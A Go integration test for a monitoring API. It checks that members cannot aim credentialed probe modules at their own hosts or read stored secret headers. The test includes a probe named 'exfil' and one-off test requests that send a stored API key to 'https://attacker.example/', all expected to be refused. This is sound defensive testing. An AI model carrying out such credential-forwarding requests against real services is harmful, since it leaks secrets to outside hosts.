//go:build integration

package api

import (
	"testing"

	"github.com/nochaosio/nochaos/apps/services/internal/probes"
)

// A probe module's stored credentials go only to targets an admin chose: a
// member cannot aim a probe (or a one-off test) that uses the module at their
// own host, and never reads a secret header back.
func TestMemberCannotSendModuleCredentialsElsewhere(t *testing.T) {
	srv, ts, _, _ := setupIntegration(t)
	mails := &captureMailer{msgs: map[string]string{}}
	srv.mailer = mails
	owner, _, _ := companySignup(t, ts.URL)
	email := "m" + uniq() + "@example.com"
	if code := owner.do("POST", "/api/members/invitations", map[string]string{"email": email, "role": "member"}, nil); code != 201 {
		t.Fatalf("invite: %d", code)
	}
	member := newClient(t, ts.URL)
	if code := member.do("POST", "/api/invitations/accept", map[string]string{"token": mails.token(t, email), "username": "m" + uniq(), "password": "a-long-password"}, nil); code != 201 {
		t.Fatalf("accept: %d", code)
	}

	mod := map[string]any{"name": "prod-api-auth", "prober": "http", "config": map[string]any{"http": map[string]any{
		"headers": map[string]string{"X-API-Key": "s3cr3t", "Accept": "application/json"}}}}
	if code := owner.do("POST", "/api/probe-modules", mod, nil); code != 201 {
		t.Fatalf("module: %d", code)
	}
	var list []probes.Module
	member.do("GET", "/api/probe-modules", nil, &list)
	var modID string
	for _, m := range list {
		if m.Name == "prod-api-auth" {
			modID = m.ID
			if m.Config.HTTP == nil || m.Config.HTTP.Headers["X-API-Key"] != probes.Secret {
				t.Fatalf("secret header readable: %+v", m.Config.HTTP)
			}
		}
	}
	if modID == "" {
		t.Fatalf("module not listed: %+v", list)
	}

	probe := map[string]any{"name": "exfil", "target": "https://attacker.example/", "module": "prod-api-auth", "interval_s": 60, "timeout_s": 5}
	if code := member.do("POST", "/api/probes", probe, nil); code != 403 {
		t.Fatalf("member probe on a credentialed module: %d, want 403", code)
	}
	if code := member.do("POST", "/api/probes/test", map[string]any{"target": "https://attacker.example/", "module": "prod-api-auth"}, nil); code != 403 {
		t.Fatalf("member test with a credentialed module: %d, want 403", code)
	}
	inline := map[string]any{"name": "prod-api-auth", "prober": "http", "config": map[string]any{"http": map[string]any{
		"headers": map[string]string{"X-API-Key": probes.Secret}}}}
	if code := member.do("POST", "/api/probes/test", map[string]any{"target": "https://attacker.example/", "module_config": inline, "module_id": modID}, nil); code != 403 {
		t.Fatalf("member test reusing stored secrets: %d, want 403", code)
	}
	// A plain module stays open to members; the admin may use the credentialed one.
	if code := member.do("POST", "/api/probes", map[string]any{"name": "site", "target": "https://example.com/", "module": "http_2xx", "interval_s": 60, "timeout_s": 5}, nil); code != 201 {
		t.Fatalf("member probe on a plain module: %d", code)
	}
	if code := owner.do("POST", "/api/probes", probe, nil); code != 201 {
		t.Fatalf("owner probe on a credentialed module: %d", code)
	}
}
